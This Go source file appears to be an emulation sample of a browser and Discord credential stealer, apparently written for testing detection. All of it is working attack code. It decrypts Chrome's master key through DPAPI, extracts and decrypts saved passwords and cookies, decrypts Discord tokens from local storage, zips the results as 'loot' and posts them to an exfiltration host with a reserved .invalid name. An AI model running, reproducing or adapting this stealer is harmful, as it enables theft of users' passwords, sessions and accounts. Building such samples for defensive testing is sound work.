// gx_browser: what a typical Go stealer does with a Chromium profile and Discord desktop.
// The Chrome key from Local State (base64, "DPAPI" prefix, CryptUnprotectData); saved passwords and
// cookies from Login Data (copied to %TEMP% first) and Cookies through winsqlite3.dll; the Discord
// token, decrypted with the key from Discord's own Local State; all of it zipped and posted to a
// reserved (.invalid) host. Expected: the login, cookie and Discord token markers read and sent.
package main

import (
	"archive/zip"
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"syscall"
	"time"
	"unsafe"
)

var (
	crypt32   = syscall.NewLazyDLL("crypt32.dll")
	unprotect = crypt32.NewProc("CryptUnprotectData")
	localFree = syscall.NewLazyDLL("kernel32.dll").NewProc("LocalFree")
	sq        = syscall.NewLazyDLL("winsqlite3.dll")
	sqOpen    = sq.NewProc("sqlite3_open_v2")
	sqPrepare = sq.NewProc("sqlite3_prepare_v2")
	sqStep    = sq.NewProc("sqlite3_step")
	sqBlob    = sq.NewProc("sqlite3_column_blob")
	sqText    = sq.NewProc("sqlite3_column_text")
	sqBytes   = sq.NewProc("sqlite3_column_bytes")
	sqFinal   = sq.NewProc("sqlite3_finalize")
	sqClose   = sq.NewProc("sqlite3_close")
)

type dataBlob struct {
	n uint32
	p *byte
}

func dpapi(b []byte) ([]byte, error) {
	in := dataBlob{uint32(len(b)), &b[0]}
	var out dataBlob
	r, _, err := unprotect.Call(uintptr(unsafe.Pointer(&in)), 0, 0, 0, 0, 0, uintptr(unsafe.Pointer(&out)))
	if r == 0 {
		return nil, err
	}
	res := append([]byte(nil), unsafe.Slice(out.p, out.n)...)
	localFree.Call(uintptr(unsafe.Pointer(out.p)))
	return res, nil
}

func masterKey(localState string) ([]byte, error) {
	raw, err := os.ReadFile(localState)
	if err != nil {
		return nil, err
	}
	var ls struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(raw, &ls); err != nil {
		return nil, err
	}
	k, err := base64.StdEncoding.DecodeString(ls.OSCrypt.EncryptedKey)
	if err != nil || len(k) < 6 || string(k[:5]) != "DPAPI" {
		return nil, errors.New("bad key")
	}
	return dpapi(k[5:])
}

func v10(key, v []byte) (string, error) {
	if len(v) < 31 || string(v[:3]) != "v10" {
		return "", errors.New("not v10")
	}
	b, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	g, err := cipher.NewGCM(b)
	if err != nil {
		return "", err
	}
	p, err := g.Open(nil, v[3:15], v[15:], nil)
	return string(p), err
}

func cstr(s string) uintptr {
	b := append([]byte(s), 0)
	return uintptr(unsafe.Pointer(&b[0]))
}

func column(st uintptr, i int, text bool) []byte {
	var p uintptr
	if text {
		p, _, _ = sqText.Call(st, uintptr(i))
	} else {
		p, _, _ = sqBlob.Call(st, uintptr(i))
	}
	n, _, _ := sqBytes.Call(st, uintptr(i))
	if p == 0 || n == 0 {
		return nil
	}
	return append([]byte(nil), unsafe.Slice((*byte)(unsafe.Pointer(p)), int(int32(n)))...)
}

func query(path, sql string, cols int) [][][]byte {
	var db, st uintptr
	if r, _, _ := sqOpen.Call(cstr(path), uintptr(unsafe.Pointer(&db)), 1, 0); r != 0 {
		return nil
	}
	defer sqClose.Call(db)
	if r, _, _ := sqPrepare.Call(db, cstr(sql), ^uintptr(0), uintptr(unsafe.Pointer(&st)), 0); r != 0 {
		return nil
	}
	defer sqFinal.Call(st)
	var rows [][][]byte
	for {
		if r, _, _ := sqStep.Call(st); r != 100 {
			break
		}
		row := make([][]byte, cols)
		for i := range row {
			row[i] = column(st, i, i < cols-1)
		}
		rows = append(rows, row)
	}
	return rows
}

func main() {
	local, roaming := os.Getenv("LOCALAPPDATA"), os.Getenv("APPDATA")
	chrome := filepath.Join(local, "Google", "Chrome", "User Data")
	out := map[string][]string{}
	if key, err := masterKey(filepath.Join(chrome, "Local State")); err == nil {
		// Copy the database first, as stealers do (the browser keeps it locked).
		tmp := filepath.Join(os.TempDir(), "ld.tmp")
		if b, err := os.ReadFile(filepath.Join(chrome, "Default", "Login Data")); err == nil && os.WriteFile(tmp, b, 0o600) == nil {
			for _, r := range query(tmp, "SELECT origin_url, username_value, password_value FROM logins", 3) {
				if p, err := v10(key, r[2]); err == nil {
					out["passwords"] = append(out["passwords"], fmt.Sprintf("%s %s %s", r[0], r[1], p))
				}
			}
		}
		for _, r := range query(filepath.Join(chrome, "Default", "Network", "Cookies"),
			"SELECT host_key, name, encrypted_value FROM cookies", 3) {
			if v, err := v10(key, r[2]); err == nil {
				out["cookies"] = append(out["cookies"], fmt.Sprintf("%s %s=%s", r[0], r[1], v))
			}
		}
	}
	discord := filepath.Join(roaming, "discord")
	if key, err := masterKey(filepath.Join(discord, "Local State")); err == nil {
		re := regexp.MustCompile(`dQw4w9WgXcQ:[A-Za-z0-9+/=]+`)
		files, _ := filepath.Glob(filepath.Join(discord, "Local Storage", "leveldb", "*.ldb"))
		for _, f := range files {
			b, _ := os.ReadFile(f)
			for _, m := range re.FindAll(b, -1) {
				if enc, err := base64.StdEncoding.DecodeString(string(m[12:])); err == nil {
					if t, err := v10(key, enc); err == nil {
						out["tokens"] = append(out["tokens"], t)
					}
				}
			}
		}
	}
	var zbuf bytes.Buffer
	zw := zip.NewWriter(&zbuf)
	w, _ := zw.Create("loot.json")
	json.NewEncoder(w).Encode(out)
	zw.Close()
	status := "none"
	client := &http.Client{Timeout: 20 * time.Second}
	if resp, err := client.Post("http://exfil.wainemu.invalid/loot", "application/zip", &zbuf); err == nil {
		resp.Body.Close()
		status = fmt.Sprint(resp.StatusCode)
	}
	msg := fmt.Sprintf("gx-browser: passwords=%d cookies=%d tokens=%d sent=%s",
		len(out["passwords"]), len(out["cookies"]), len(out["tokens"]), status)
	os.WriteFile(`C:\result_gobrowser.txt`, []byte(msg), 0o644)
	fmt.Println(msg)
}
